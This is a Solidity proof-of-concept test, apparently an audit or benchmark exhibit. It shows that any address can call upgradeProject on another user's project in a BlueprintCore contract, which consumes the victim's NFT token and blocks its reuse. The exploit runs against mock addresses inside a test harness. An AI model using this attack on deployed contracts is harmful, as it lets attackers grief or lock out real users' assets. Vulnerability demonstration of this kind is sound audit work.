// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract Exploit_579_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        uint256 tokenId = 0;
        bytes32 projectId1 = bytes32(uint256(1));
        bytes32 projectId2 = bytes32(uint256(2));

        MockERC721 nft = new MockERC721();
        nft.mint(victim, tokenId);
        blueprint.setNFTContractAddress(address(nft));

        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId1,
            "proposal",
            address(0),
            "url",
            tokenId
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreateAgentWithNFT", address(blueprint), data1);
        assertTrue(okBefore, "initial NFT agent creation failed");

        vm.prank(attacker);
        blueprint.upgradeProject(projectId1);

        assertEq(
            uint8(blueprint.nftTokenIdMap(tokenId)),
            uint8(BlueprintCore.Status.Pickup),
            "NFT token not consumed"
        );

        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId2,
            "proposal",
            address(0),
            "url",
            tokenId
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreateAgentWithNFT", address(blueprint), data2);
        assertFalse(okAfter, "victim retried with consumed NFT token");
    }
}
